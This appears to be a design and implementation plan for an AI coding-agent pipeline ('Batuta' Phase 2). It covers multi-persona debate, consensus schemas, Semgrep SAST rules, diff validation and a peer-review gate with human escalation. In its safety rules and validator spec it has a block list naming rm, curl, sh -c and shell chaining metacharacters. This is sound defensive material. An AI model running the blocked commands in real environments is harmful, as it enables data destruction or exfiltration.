# Batuta — Phase 2 Detailed Implementation Plan

> **Target Audience:** Autonomous Coding Agents / Lower-Tier Implementation Models  
> **Scope:** Phase 2 — Multi-Agent Deliberation Plane (Bounded 6-Turn Group Chat), Unanimous 3-Way Consensus Gate (`ImplementationSpec`, `TestPlan`, `AuditVerdict`), Hydrated Repo Map Context & Debate Annotations, Expanded Semgrep SAST Rules, Deterministic Diff-vs-Spec & Test Coverage Validator, and Post-Implementation Peer Critique (`Code Review`) Gate.  
> **Reference Documents:** `docs/01` through `docs/05` and `docs/System Prompts & Agent Blueprints.md` (Sections 1, 4, 5, 6, 7, 8, 10).

---

## 0. Strict Implementation Rules & Phase 1 Baseline

Before writing any code, read and follow every rule below. **Violating any rule is a blocking failure.**

### 0.1 Non-Negotiable Invariants
1. **100% Backward Compatibility with Phase 1 Tests:** All existing tests in `tests/test_phase1_pipeline.py`, `tests/test_gateway_and_proxy.py`, `tests/test_knowledge_lifecycle.py`, `tests/test_workflow_checkpoint.py`, and `tests/test_docker_integration.py` MUST continue to pass without deleting or weakening a single assertion.
   - Keep `build_phase1_graph(...)` in `src/batuta/graph/workflow.py` intact so Phase 1 tests continue exercising the Phase 1 graph directly.
   - Do NOT change `security_auditor: {min_rank: 3, max_rank: 4}` or `implementer_coder: {min_rank: 2, max_rank: 4}` in `config/models.yaml` (`test_agent_overrides_clamping` asserts those exact values!).
2. **Code Style & Type Checking:** The codebase uses Python 3.11+ native type annotations (`list[str]`, `dict[str, Any]`, `str | None`, `collections.abc.Callable`) enforced by `ruff` (`line-length = 100`, `target-version = "py311"`) and `mypy` (`check_untyped_defs = true`). Every new and edited file MUST pass `.venv/bin/ruff check src/ tests/` and `.venv/bin/mypy src/batuta/` with zero errors.
3. **Provider-Agnostic N-Tier Routing Only:** Never import or call vendor SDKs (`openai`, `anthropic`, `google-generativeai`) directly in deliberation, persona, or review modules. Every LLM call MUST go through `ModelRegistry.chat_completion` / `ModelRegistry.achat_completion` (`src/batuta/gateway/model_registry.py`).
4. **Hard 6-Turn Deliberation Cap & Unanimous 3-Way Sign-Off:**
   - Pre-implementation debate is strictly capped at **6 turns total** (`MAX_DEBATE_TURNS = 6`, maximum 2 rounds across `LeadArchitect -> QATestStrategist -> SecurityAuditor`).
   - Transition from `DEBATING` to sandboxed implementation is ONLY permitted when ALL THREE conditions hold simultaneously:
     1. `ImplementationSpec.consensus_status == "FINALIZED"`
     2. `TestPlan.qa_sign_off == "APPROVED"`
     3. `AuditVerdict.verdict == "APPROVED"` (with `AuditVerdict.phase == "PRE_IMPLEMENTATION_DESIGN"`)
   - Reaching Turn 6 without unanimous three-way sign-off MUST halt progression and trigger a LangGraph `interrupt()` HITL deadlock escalation.
5. **Breaking Change Governance:** Even when unanimous 3-way sign-off is achieved, if `ImplementationSpec.breaking_change is True`, the graph MUST pause at `hitl_escalation` (`interrupt()`) for explicit human approval before provisioning the sandbox.
6. **Post-Implementation Diff Review & Veto Authority:**
   - Passing `run_verification` (`overall_passed == True`) MUST route to `run_peer_review` (`CODE_REVIEW` state), NOT directly to `publish_draft_pr`.
   - Keep the sandbox session ALIVE across `run_verification -> run_peer_review` so that if `run_peer_review` rejects the diff on the 1st rejection, execution loops back to `run_implementer` inside the active workspace. Only destroy the sandbox inside `publish_draft_pr` or `hitl_escalation`.
   - Two consecutive peer-review rejections (`peer_review_rejections >= 2`) or exhausted `max_attempts` MUST escalate immediately to `hitl_escalation` (`interrupt()`).
7. **Safe Command Allowlisting on `TestPlan.required_commands`:** Because `TestPlan.required_commands` comes from an LLM output, NEVER execute arbitrary shell commands (`rm`, `curl`, `sh -c`, `;`, `&&`, `|`). Validate every command against a strict test-runner allowlist before executing inside the sandbox.

---

## 1. Target Repository Layout (Phase 2 Additions & Updates)

```text
batuta/
├── .batuta/
│   └── knowledge/
│       ├── architecture_map.json
│       ├── quirks_and_gotchas.md
│       ├── failure_lessons.json
│       └── quarantine.json
├── config/
│   ├── models.yaml                       # UPDATED: Add lead_architect & qa_strategist overrides
│   └── sandbox.yaml
├── docker/
│   ├── Dockerfile.sandbox
│   ├── entrypoint.sh
│   └── semgrep-rules.yaml                # UPDATED: Expanded OWASP/CWE SAST ruleset
├── src/batuta/
│   ├── __init__.py                       # UPDATED: Bump __version__ = "0.3.0"
│   ├── cli.py                            # UPDATED: Add --phase {1,2} (default 2) + debate telemetry
│   ├── deliberation/                     # NEW PACKAGE: Inner Deliberation Plane & Peer Review
│   │   ├── __init__.py                   # NEW: Public exports
│   │   ├── schemas.py                    # NEW: ImplementationSpec, TestPlan, AuditVerdict, Debate & Review models
│   │   ├── prompts.py                    # NEW: System prompts & turn templates for Architect, QA, Security
│   │   ├── repo_context.py               # NEW: AST & file-slice repository map extractor for debate
│   │   ├── personas.py                   # NEW: Provider-agnostic persona agents backed by ModelRegistry
│   │   ├── group_chat.py                 # NEW: Bounded 6-turn group chat orchestrator + optional AG2 adapter
│   │   └── peer_review.py                # NEW: Post-implementation Security + QA diff review gate
│   ├── gateway/
│   │   ├── __init__.py
│   │   ├── model_registry.py
│   │   └── proxy.py
│   ├── knowledge/
│   │   ├── __init__.py
│   │   ├── schemas.py                    # UPDATED: Add DEBATE & CODE_REVIEW phases + CandidateInsight alias normalizer
│   │   ├── store.py
│   │   └── retrospective.py
│   ├── sandbox/
│   │   ├── __init__.py
│   │   └── manager.py
│   ├── workers/
│   │   ├── __init__.py
│   │   └── coding_harness.py             # UPDATED: Consume ImplementationSpec & TestPlan in prompts & scope check
│   ├── verification/
│   │   ├── __init__.py
│   │   ├── gate_runner.py                # UPDATED: Safe TestPlan.required_commands integration
│   │   └── diff_validator.py             # NEW: Deterministic diff-vs-spec & required-tests validator
│   ├── graph/
│   │   ├── __init__.py
│   │   ├── state.py                      # UPDATED: Add BatutaPhase2State / Phase 2 status literals & fields
│   │   └── workflow.py                   # UPDATED: Keep build_phase1_graph + add build_phase2_graph
│   └── vcs/
│       ├── __init__.py
│       └── pr_publisher.py               # UPDATED: Include debate, test plan & audit summaries + peer-review gate check
├── tests/
│   ├── test_phase1_pipeline.py           # EXISTING (must stay green)
│   ├── test_gateway_and_proxy.py         # EXISTING (must stay green)
│   ├── test_knowledge_lifecycle.py       # EXISTING (must stay green)
│   ├── test_workflow_checkpoint.py       # EXISTING (must stay green)
│   ├── test_docker_integration.py        # EXISTING (must stay green)
│   ├── test_deliberation_group_chat.py   # NEW: 6-turn debate, Round-1 early exit, deadlock & JSON parsing tests
│   ├── test_diff_and_sast_gates.py       # NEW: DiffSpecValidator, missing-tests rejection & new Semgrep rules tests
│   ├── test_peer_review_gate.py          # NEW: Post-implementation diff approval, rework loop & 2-strike veto tests
│   └── test_phase2_workflow_e2e.py       # NEW: Full Phase 2 LangGraph E2E, breaking-change HITL & annotation tests
└── pyproject.toml                        # UPDATED: Bump version 0.3.0 + optional ag2 extra
```

---

## 2. Step-by-Step Implementation Specification

Execute **Steps 1 through 10** in exact order. Run `.venv/bin/pytest -q` after each step to catch regressions immediately.

---

### Step 1: Configuration, Packaging & Knowledge Schema Harmonization

#### 1.1 Update `pyproject.toml` and `src/batuta/__init__.py`
1. In `pyproject.toml`:
   - Bump `version = "0.3.0"`.
   - Under `[project.optional-dependencies]`, keep `dev` unchanged and add optional `ag2` support (do NOT add `ag2` to mandatory `dependencies` because `litellm` uses `openai>=2.20` on Python 3.14):
     ```toml
     ag2 = [
         "ag2>=0.3.0",
     ]
     ```
2. In `src/batuta/__init__.py`:
   - Update `__version__ = "0.3.0"`.

#### 1.2 Update `config/models.yaml`
Keep `security_auditor` (`min_rank: 3, max_rank: 4`) and `implementer_coder` (`min_rank: 2, max_rank: 4`) **unchanged**, and append overrides for the new Phase 2 deliberation personas:
```yaml
agent_overrides:
  security_auditor:
    min_rank: 3
    max_rank: 4
  implementer_coder:
    min_rank: 2
    max_rank: 4
  lead_architect:
    min_rank: 3
    max_rank: 4
  qa_strategist:
    min_rank: 3
    max_rank: 4
```
*(Note: Persona classes will request `requested_rank = model_registry.max_rank` by default so they run at Top Rank / Rank N = 4, while `min_rank: 3` allows custom 3-rank configurations to work cleanly.)*

#### 1.3 Upgrade `src/batuta/knowledge/schemas.py`
1. Expand `SessionAnnotation.phase` literal to include Phase 2 stages:
   ```python
   AnnotationPhase = Literal["HYDRATE", "DEBATE", "IMPLEMENT", "VERIFY", "CODE_REVIEW", "HITL"]
   ```
   Update `SessionAnnotation.phase` and `KnowledgeStore.record_annotation(phase: AnnotationPhase, ...)` in `src/batuta/knowledge/store.py` to use `AnnotationPhase`.
2. Add a `@model_validator(mode="before")` on `CandidateInsight` so both the Phase 1 schema fields (`category`, `target_files`, `summary`, `evidence`, `confidence_score`) AND the blueprint prompt alias fields (`CONVENTION`/`TRAP`/`BOUNDARY`/`ARCHITECTURAL_PATTERN`, `target_paths`, `observation`, `recommended_rule`, `confidence`) normalize cleanly without `ValidationError`:
   ```python
   _CATEGORY_ALIASES: dict[str, EntryCategory] = {
       "CONVENTION": "INVARIANT",
       "ARCHITECTURAL_PATTERN": "INVARIANT",
       "ARCHITECTURE": "INVARIANT",
       "TRAP": "GOTCHA",
       "BOUNDARY": "COMPONENT_BOUNDARY",
       "MODULE_BOUNDARY": "COMPONENT_BOUNDARY",
   }

   class CandidateInsight(BaseModel):
       category: EntryCategory
       target_files: list[str]
       summary: str
       evidence: str
       confidence_score: float = Field(ge=0.0, le=1.0, default=0.9)

       @model_validator(mode="before")
       @classmethod
       def _normalize_blueprint_aliases(cls, data: Any) -> Any:
           if not isinstance(data, dict):
               return data
           out = dict(data)
           raw_cat = str(out.get("category", "")).upper()
           if raw_cat in _CATEGORY_ALIASES:
               out["category"] = _CATEGORY_ALIASES[raw_cat]
           if "target_files" not in out and "target_paths" in out:
               out["target_files"] = out.pop("target_paths")
           if "summary" not in out and "observation" in out:
               out["summary"] = out.pop("observation")
           if "evidence" not in out and "recommended_rule" in out:
               out["evidence"] = out.pop("recommended_rule")
           if "confidence_score" not in out and "confidence" in out:
               out["confidence_score"] = out.pop("confidence")
           return out
   ```

---

### Step 2: Deliberation Schemas & Persona System Prompts (`src/batuta/deliberation/`)

Create package directory `src/batuta/deliberation/` with `__init__.py`, `schemas.py`, and `prompts.py`.

#### 2.1 Create `src/batuta/deliberation/schemas.py`
Define exact Pydantic v2 contracts matching `docs/System Prompts & Agent Blueprints.md` Sections 4, 5, and 6:

```python
from typing import Literal
from pydantic import BaseModel, Field
from batuta.gateway.model_registry import ModelBindingMetadata
from batuta.knowledge.schemas import CandidateInsight

MAX_DEBATE_TURNS: int = 6

PersonaRole = Literal["LEAD_ARCHITECT", "QA_STRATEGIST", "SECURITY_AUDITOR"]


class FileModificationPlan(BaseModel):
    file_path: str
    action: Literal["CREATE", "MODIFY", "DELETE"]
    responsibilities: str
    public_interfaces_affected: list[str] = Field(default_factory=list)


class ImplementationSpec(BaseModel):
    model_routing: ModelBindingMetadata
    spec_id: str
    ticket_id: str
    architectural_summary: str
    design_patterns_applied: list[str] = Field(default_factory=list)
    file_plans: list[FileModificationPlan]
    step_by_step_instructions: list[str]
    modularity_and_complexity_notes: str
    breaking_change: bool = False
    implementer_min_rank: int = Field(
        default=2, ge=1, description="Minimum recommended capability rank for implementer"
    )
    consensus_status: Literal["DRAFT", "REVISED", "FINALIZED"]
    discovered_insights: list[CandidateInsight] = Field(default_factory=list)
    invalidated_knowledge_ids: list[str] = Field(default_factory=list)


class TestCaseSpec(BaseModel):
    test_name: str
    test_type: Literal["UNIT", "INTEGRATION", "REGRESSION", "SECURITY_NEGATIVE"]
    target_file: str
    given_preconditions: str
    when_action: str
    then_expected_outcome: str


class TestPlan(BaseModel):
    model_routing: ModelBindingMetadata
    plan_id: str
    ticket_id: str
    acceptance_criteria: list[str]
    test_cases: list[TestCaseSpec]
    required_commands: list[str] = Field(default_factory=lambda: ["pytest -q"])
    minimum_coverage_expectations: str
    qa_sign_off: Literal["APPROVED", "NEEDS_SPEC_REVISION"]
    blocking_concerns: list[str] = Field(default_factory=list)
    discovered_insights: list[CandidateInsight] = Field(default_factory=list)
    invalidated_knowledge_ids: list[str] = Field(default_factory=list)


class SecurityFinding(BaseModel):
    rule_id: str
    severity: Literal["CRITICAL", "HIGH", "MEDIUM", "LOW"]
    location: str
    description: str
    remediation_requirement: str


class AuditVerdict(BaseModel):
    model_routing: ModelBindingMetadata
    audit_id: str
    ticket_id: str
    phase: Literal["PRE_IMPLEMENTATION_DESIGN", "POST_IMPLEMENTATION_DIFF"]
    verdict: Literal["APPROVED", "CHANGES_REQUIRED", "REJECTED_VETO"]
    findings: list[SecurityFinding] = Field(default_factory=list)
    standards_compliance_notes: str
    veto_reason: str = ""
    discovered_insights: list[CandidateInsight] = Field(default_factory=list)
    invalidated_knowledge_ids: list[str] = Field(default_factory=list)


class QADiffReviewVerdict(BaseModel):
    model_routing: ModelBindingMetadata
    ticket_id: str
    qa_sign_off: Literal["APPROVED", "NEEDS_CODE_REVISION"]
    unmet_acceptance_criteria: list[str] = Field(default_factory=list)
    missing_or_weak_tests: list[str] = Field(default_factory=list)
    review_notes: str
    discovered_insights: list[CandidateInsight] = Field(default_factory=list)
    invalidated_knowledge_ids: list[str] = Field(default_factory=list)


class DebateTurnRecord(BaseModel):
    turn_number: int = Field(ge=1, le=MAX_DEBATE_TURNS)
    round_number: int = Field(ge=1, le=2)
    speaker: PersonaRole
    summary: str
    output_payload: dict
    model_routing: ModelBindingMetadata


class DeliberationResult(BaseModel):
    ticket_id: str
    converged: bool
    turns_used: int = Field(ge=0, le=MAX_DEBATE_TURNS)
    transcript: list[DebateTurnRecord] = Field(default_factory=list)
    implementation_spec: ImplementationSpec | None = None
    test_plan: TestPlan | None = None
    audit_verdict: AuditVerdict | None = None
    requires_breaking_change_hitl: bool = False
    deadlock_reason: str | None = None
    discovered_insights: list[CandidateInsight] = Field(default_factory=list)
    invalidated_knowledge_ids: list[str] = Field(default_factory=list)


class PeerReviewResult(BaseModel):
    ticket_id: str
    approved: bool
    vetoed: bool
    diff_validation_errors: list[str] = Field(default_factory=list)
    audit_verdict: AuditVerdict | None = None
    qa_verdict: QADiffReviewVerdict | None = None
    actionable_remediation: list[str] = Field(default_factory=list)
    discovered_insights: list[CandidateInsight] = Field(default_factory=list)
    invalidated_knowledge_ids: list[str] = Field(default_factory=list)


def is_unanimous_consensus(
    spec: ImplementationSpec | None,
    test_plan: TestPlan | None,
    audit_verdict: AuditVerdict | None,
) -> bool:
    """Hard three-way consensus predicate required to exit the Deliberation Plane."""
    if spec is None or test_plan is None or audit_verdict is None:
        return False
    return (
        spec.consensus_status == "FINALIZED"
        and test_plan.qa_sign_off == "APPROVED"
        and audit_verdict.phase == "PRE_IMPLEMENTATION_DESIGN"
        and audit_verdict.verdict == "APPROVED"
    )
```

#### 2.2 Create `src/batuta/deliberation/prompts.py`
Define the exact system prompts and user-turn builders for all three personas, verbatim-aligned with `docs/System Prompts & Agent Blueprints.md` Sections 4, 5, and 6:
1. `LEAD_ARCHITECT_SYSTEM_PROMPT`:
   - Enforces 6-turn bounded debate discipline, Domain-Driven modularity, Single Responsibility, `implementer_min_rank` sizing (`1..2` for <=3 well-scoped files, higher up to `N` for >3 files or concurrency/complex algorithms), `breaking_change = True` when altering public APIs or DB schemas, `[SUSPECT]` knowledge verification, and strict JSON output matching `ImplementationSpec` (excluding `model_routing`, which is injected deterministically by the gateway wrapper).
2. `QA_STRATEGIST_SYSTEM_PROMPT`:
   - Enforces adversarial critique of unhandled null/empty states, boundary conditions, concurrency races, backward compatibility, and failure recovery; maps every acceptance criterion to at least one `TestCaseSpec` (`UNIT`, `INTEGRATION`, `REGRESSION`, `SECURITY_NEGATIVE`); sets `qa_sign_off = "NEEDS_SPEC_REVISION"` with `blocking_concerns` if unmockable/untestable, or `"APPROVED"` once testable.
3. `QA_DIFF_REVIEW_SYSTEM_PROMPT`:
   - Used in `POST_IMPLEMENTATION_DIFF` code review to verify the final git diff and `VerificationReport` implement all `TestPlan.test_cases` and `acceptance_criteria` without deleting or weakening assertions; outputs `QADiffReviewVerdict` JSON.
4. `SECURITY_AUDITOR_SYSTEM_PROMPT`:
   - Enforces OWASP Top 10 and CWE threat modeling (injection, broken auth, SSRF, path traversal, weak crypto, race conditions, unsafe deserialization, secret exposure), modularity/style compliance, and binding veto power (`verdict = "REJECTED_VETO"` on any CRITICAL/HIGH risk in either `PRE_IMPLEMENTATION_DESIGN` or `POST_IMPLEMENTATION_DIFF`).
5. Turn-message helper functions:
   - `build_architect_turn_prompt(...)`
   - `build_qa_turn_prompt(...)`
   - `build_security_design_turn_prompt(...)`
   - `build_security_diff_review_prompt(...)`
   - `build_qa_diff_review_prompt(...)`
   Each helper embeds the exact expected JSON keys so even smaller local fallback models emit valid schema-compliant JSON on the first attempt.

---

### Step 3: Repository Map & Context Slice Extractor (`src/batuta/deliberation/repo_context.py`)

To prevent redundant repository exploration and enforce token compression (`docs/System Prompts & Agent Blueprints.md` Section 1: *"Agents receive repository maps, AST summaries, and targeted file slices rather than full repository dumps"*), create `RepoContextExtractor`:

1. **Class `RepoContextExtractor`**:
   ```python
   class RepoContextExtractor:
       def __init__(self, max_file_chars: int = 4000, max_total_chars: int = 16000) -> None:
           self.max_file_chars = max_file_chars
           self.max_total_chars = max_total_chars
   ```
2. **AST Symbol Summary (`summarize_python_ast(source: str, rel_path: str) -> str`)**:
   - Uses Python's standard-library `ast.parse(source)` (gracefully catching `SyntaxError` for non-Python or broken files).
   - Extracts top-level imports, class names with base classes & method names/signatures (`def foo(a: int) -> str`), and top-level function/async-function signatures into a compact outline (`10–30 lines` per file instead of hundreds of lines).
3. **Repository Tree & Target Slice Builder (`build_deliberation_context(repo_path: str | Path | None, target_files: list[str], hydrated_context: dict[str, Any] | None = None) -> str`)**:
   - If `repo_path` exists locally:
     1. Lists top-level tracked source/test files (`git -C <repo_path> ls-files` capped at 80 entries, ignoring `.venv`, `__pycache__`, `.git`, `node_modules`).
     2. Generates AST symbol summaries for sibling Python modules in the same package as `target_files`.
     3. Includes bounded file slices (`<= max_file_chars` per file) of existing `target_files`.
   - Formats `hydrated_context` (`[ACTIVE]` invariants/lessons, `[SUSPECT - RE-VERIFY AGAINST CODE]` entries, and `quirks_markdown`) into a dedicated `## Pre-Hydrated Codebase Memory` section so all three deliberation personas inspect `[SUSPECT]` entries and emit `discovered_insights` / `invalidated_knowledge_ids` during debate.
   - Truncates total output cleanly at `max_total_chars`.

---

### Step 4: Persona Agents & Bounded 6-Turn Group Chat (`src/batuta/deliberation/personas.py` & `group_chat.py`)

#### 4.1 Create `src/batuta/deliberation/personas.py`
1. **Robust Structured JSON Parser (`extract_json_object(raw_text: str) -> dict[str, Any]`)**:
   - Strips optional markdown code fences (` ```json ... ``` ` or ` ``` ... ``` `) and leading/trailing prose around the outermost `{ ... }` JSON object before calling `json.loads(...)`.
   - Raises `ValueError("Model output did not contain valid JSON object")` if parsing fails.
2. **Persona Classes (all calling `ModelRegistry` with zero vendor lock-in)**:
   - `LeadArchitectAgent`:
     - `agent_name = "lead_architect"`, default `requested_rank = registry.max_rank` (Top Rank / Rank N).
     - `propose_or_revise_spec(...) -> ImplementationSpec`: calls `registry.chat_completion(requested_rank=..., messages=..., agent_name="lead_architect", temperature=0.1)`, parses JSON via `extract_json_object`, injects `"model_routing": metadata.model_dump()`, `"ticket_id": ticket_id`, and defaults `"spec_id"` if omitted, then validates and returns `ImplementationSpec(**parsed)`.
   - `QATestStrategistAgent`:
     - `agent_name = "qa_strategist"`, default `requested_rank = registry.max_rank`.
     - `review_spec_and_plan_tests(...) -> TestPlan`: produces validated `TestPlan` with `model_routing`.
     - `review_post_implementation_diff(...) -> QADiffReviewVerdict`: produces validated `QADiffReviewVerdict` during post-implementation code review.
   - `SecurityStandardsAuditorAgent`:
     - `agent_name = "security_auditor"`, default `requested_rank = registry.max_rank`.
     - `audit_design(...) -> AuditVerdict`: forces `phase = "PRE_IMPLEMENTATION_DESIGN"`, produces validated `AuditVerdict`.
     - `audit_diff(...) -> AuditVerdict`: forces `phase = "POST_IMPLEMENTATION_DIFF"`, produces validated `AuditVerdict`.
   - **JSON Self-Repair Retry (1 inline retry on malformed JSON):** Inside a shared `_invoke_structured(registry, rank, agent_name, messages, schema_cls, extra_fields)` helper, if `extract_json_object` or `schema_cls(**data)` raises `(ValueError, ValidationError)`, send 1 corrective follow-up message containing the exact Pydantic validation error at the same rank before propagating failure.

#### 4.2 Create `src/batuta/deliberation/group_chat.py`
Per `docs/03` Section 1 (*"wrapping the debate step behind a clean LangGraph node interface prevents vendor/API lock-in"*), implement a clean orchestrator interface with both a zero-lock-in native orchestrator and an optional AutoGen / AG2 adapter:

1. **Exact 6-Turn Bounded Deliberation Loop (`BatutaGroupChatOrchestrator`)**:
   ```python
   class BatutaGroupChatOrchestrator:
       def __init__(
           self,
           model_registry: ModelRegistry,
           architect: LeadArchitectAgent | None = None,
           qa_strategist: QATestStrategistAgent | None = None,
           security_auditor: SecurityStandardsAuditorAgent | None = None,
           context_extractor: RepoContextExtractor | None = None,
           dry_run: bool = False,
       ) -> None: ...
   ```
   - Method `run_debate(ticket_id: str, title: str, description: str, target_files: list[str], repo_path: str | None = None, hydrated_context: dict[str, Any] | None = None, human_revision_notes: str | None = None) -> DeliberationResult`:
     - **Dry-Run Mode (`self.dry_run is True`):** Deterministically constructs a converged 3-turn `DeliberationResult` (`ImplementationSpec` with `consensus_status="FINALIZED"`, `file_plans` mapped from `target_files`, `implementer_min_rank=1`; `TestPlan` with `qa_sign_off="APPROVED"`; `AuditVerdict` with `verdict="APPROVED"`) without network calls so `batuta run --dry-run` works offline.
     - **Live Bounded Debate Mode (`max 6 turns = 2 rounds of 3 speakers`):**
       - Builds compressed repo + knowledge context once via `self.context_extractor.build_deliberation_context(...)`.
       - Maintains `transcript: list[DebateTurnRecord] = []`.
       - **Round 1 (Turns 1, 2, 3):**
         - **Turn 1 (`LEAD_ARCHITECT`, round 1):** Proposes initial `ImplementationSpec` from ticket + repo map + hydrated knowledge (+ `human_revision_notes` if resuming from HITL `REVISE`). Appends `DebateTurnRecord(turn_number=1, ...)`.
         - **Turn 2 (`QA_STRATEGIST`, round 1):** Critiques Turn 1 `ImplementationSpec`; emits `TestPlan`. Appends `DebateTurnRecord(turn_number=2, ...)`.
         - **Turn 3 (`SECURITY_AUDITOR`, round 1):** Audits Turn 1 `ImplementationSpec` + Turn 2 `TestPlan`; emits `AuditVerdict(phase="PRE_IMPLEMENTATION_DESIGN")`. Appends `DebateTurnRecord(turn_number=3, ...)`.
         - **Round 1 Convergence Check:** Call `is_unanimous_consensus(spec, test_plan, audit_verdict)`.
           - If `True`: stop immediately at `turns_used = 3` (`converged = True`)!
       - **Round 2 (Turns 4, 5, 6 — ONLY if Round 1 did not achieve unanimous 3-way sign-off):**
         - **Turn 4 (`LEAD_ARCHITECT`, round 2):** Receives QA's `blocking_concerns` and Security's `findings` + `veto_reason`; emits revised `ImplementationSpec`. Appends `DebateTurnRecord(turn_number=4, ...)`.
         - **Turn 5 (`QA_STRATEGIST`, round 2):** Evaluates Turn 4 revised `ImplementationSpec`; emits updated `TestPlan`. Appends `DebateTurnRecord(turn_number=5, ...)`.
         - **Turn 6 (`SECURITY_AUDITOR`, round 2):** Evaluates Turn 4 `ImplementationSpec` + Turn 5 `TestPlan`; emits final `AuditVerdict(phase="PRE_IMPLEMENTATION_DESIGN")`. Appends `DebateTurnRecord(turn_number=6, ...)`.
       - **Final Consensus & Deadlock Evaluation:**
         - `converged = is_unanimous_consensus(spec, test_plan, audit_verdict)`
         - `requires_breaking_change_hitl = bool(spec and spec.breaking_change)`
         - If not `converged`: build concise `deadlock_reason` listing whichever sign-offs failed (`consensus_status`, `qa_sign_off` + `blocking_concerns`, `audit_verdict.verdict` + `veto_reason`).
         - Deduplicate and aggregate all `discovered_insights` and `invalidated_knowledge_ids` emitted across all recorded turns!
         - Return `DeliberationResult(...)`.

2. **Optional AutoGen / AG2 Group Chat Adapter (`AG2GroupChatAdapter`)**:
   - In `src/batuta/deliberation/group_chat.py`, implement `AG2GroupChatAdapter` that checks `importlib.util.find_spec("autogen")`:
     - When `autogen` (`ag2`) is installed and `use_ag2=True` is requested, instantiates three `autogen.ConversableAgent` participants (`LeadArchitect`, `QATestStrategist`, `SecurityAuditor`) with `register_reply` callbacks wired directly to `LeadArchitectAgent`, `QATestStrategistAgent`, and `SecurityStandardsAuditorAgent` inside an `autogen.GroupChat(..., speaker_selection_method="round_robin", max_round=6)`!
     - When `autogen` is not installed in the Python environment, cleanly delegates to `BatutaGroupChatOrchestrator` so behavior, schemas, N-tier failover, and 6-turn bounds are 100% identical in all environments.

---

### Step 5: Expanded Semgrep SAST Rules & Deterministic Diff Validator

#### 5.1 Expand `docker/semgrep-rules.yaml`
Keep all 6 existing Phase 1 rules (`batuta-subprocess-shell-true`, `batuta-eval-injection`, `batuta-unsafe-yaml-load`, `batuta-unsafe-pickle-loads`, `batuta-sql-string-format`, `batuta-hardcoded-temp-file`) and append these Phase 2 OWASP/CWE rules (all `severity: ERROR`, `languages: [python]`):
1. `batuta-tls-verify-disabled`: flags `requests.$METHOD(..., verify=False, ...)` and `httpx.$METHOD(..., verify=False, ...)` (CWE-295 improper certificate validation).
2. `batuta-weak-crypto-hash`: flags `hashlib.md5(...)` and `hashlib.sha1(...)` (CWE-327 broken/risky cryptographic hash).
3. `batuta-unsafe-tar-extractall`: flags `$TAR.extractall()` without `filter=` argument (CWE-22 arbitrary file overwrite / tar slip).
4. `batuta-unsafe-xml-etree`: flags `xml.etree.ElementTree.parse(...)` and `xml.etree.ElementTree.fromstring(...)` recommending `defusedxml` (CWE-611 XXE).

#### 5.2 Create `src/batuta/verification/diff_validator.py` (`DiffSpecValidator`)
Per `docs/04` Phase 2 Deliverables & Exit Criteria (*"Automated diff-checking mechanism matching output against specifications"* and *"patches introducing known SAST violations or missing required tests are automatically rejected"*):

```python
class DiffSpecValidator:
    """Deterministically validates workspace git diffs against ImplementationSpec and TestPlan."""
```
Implement three static/instance methods:

1. **`extract_workspace_diff(workspace_path: str, max_chars: int = 24000) -> str`**:
   - If `workspace_path` has `.git`:
     - Runs `git -C <workspace_path> diff HEAD` to capture tracked file diffs.
     - Also appends unified diff previews for any untracked newly created files (`git -C <workspace_path> ls-files --others --exclude-standard`) so newly added test/source files are visible to the Security Auditor and QA Strategist!
   - Truncates at `max_chars` with a clear `[DIFF TRUNCATED]` marker if oversized.

2. **`validate_against_spec_and_test_plan(workspace_path: str, modified_files: list[str], added_test_files: list[str], spec: ImplementationSpec, test_plan: TestPlan, dry_run: bool = False) -> list[str]`**:
   Returns a list of deterministic violation strings (`[]` means all checks passed):
   - If `dry_run` is `True`: return `[]`.
   - **Check 1 — Planned File Actions (`spec.file_plans`):**
     - Build `planned_by_path = {fp.file_path: fp.action for fp in spec.file_plans}`.
     - Every path in `modified_files` MUST exist in `planned_by_path` with `action in ("CREATE", "MODIFY", "DELETE")`; otherwise append `"Unauthorized modification outside ImplementationSpec.file_plans: <path>"`.
     - For every `fp` with `fp.action == "CREATE"`: verify `(Path(workspace_path) / fp.file_path).exists()`, otherwise append `"Missing planned CREATE file from ImplementationSpec: <fp.file_path>"`.
     - For every `fp` with `fp.action == "DELETE"`: verify `not (Path(workspace_path) / fp.file_path).exists()`, otherwise append `"Planned DELETE file still exists in workspace: <fp.file_path>"`.
   - **Check 2 — Required Tests Enforcement (`test_plan.test_cases`):**
     - For every `tc` in `test_plan.test_cases`:
       - Verify `target_test_path = Path(workspace_path) / tc.target_file` exists; if missing, append `"Missing required test file from TestPlan: <tc.target_file> (for <tc.test_name>)"`.
       - If `target_test_path` exists and `tc.test_name` starts with `test_`, check whether `def {tc.test_name}` or `async def {tc.test_name}` appears in `target_test_path.read_text()`; if missing, append `"Missing required test function '<tc.test_name>' in <tc.target_file>"`.

3. **`sanitize_test_plan_commands(commands: list[str]) -> list[str]`**:
   - Filters `TestPlan.required_commands` against a strict safe prefix allowlist:
     - Allowed executable tokens (`shlex.split(cmd)[0]`): `"pytest"`, `"ruff"`, `"mypy"`, or `cmd[:3] == ["python", "-m", "pytest"]` / `["python3", "-m", "pytest"]` / `["python", "-m", "unittest"]`.
     - Rejects any command string containing shell metacharacters (`;`, `&&`, `||`, `|`, `` ` ``, `$(`, `>`, `<`, `\n`).
   - Returns only validated safe command strings.

---

### Step 6: Post-Implementation Peer Critique Gate (`src/batuta/deliberation/peer_review.py`)

Per `docs/02` Sections 1 & 4.5 (*"During the `Code Review` phase, a post-implementation peer review gate requires both the Security & Standards Auditor (`AuditVerdict.phase == 'POST_IMPLEMENTATION_DIFF'`, `verdict == 'APPROVED'`) and QA & Test Strategist to sign off on the final diff against the `ImplementationSpec` and `TestPlan` before PR creation"*), create `PostImplementationPeerReviewer`:

```python
class PostImplementationPeerReviewer:
    def __init__(
        self,
        model_registry: ModelRegistry,
        security_auditor: SecurityStandardsAuditorAgent | None = None,
        qa_strategist: QATestStrategistAgent | None = None,
        diff_validator: DiffSpecValidator | None = None,
        dry_run: bool = False,
    ) -> None: ...
```

Implement `review_patch(...) -> PeerReviewResult`:
```python
def review_patch(
    self,
    ticket_id: str,
    workspace_path: str,
    spec: ImplementationSpec,
    test_plan: TestPlan,
    patch_result: dict[str, Any],
    verification_report: dict[str, Any],
    hydrated_context: dict[str, Any] | None = None,
) -> PeerReviewResult:
```
1. **Step A — Deterministic Spec & Test Validation:**
   - Call `diff_errors = self.diff_validator.validate_against_spec_and_test_plan(workspace_path=workspace_path, modified_files=patch_result.get("modified_files", []), added_test_files=patch_result.get("added_test_files", []), spec=spec, test_plan=test_plan, dry_run=self.dry_run)`.
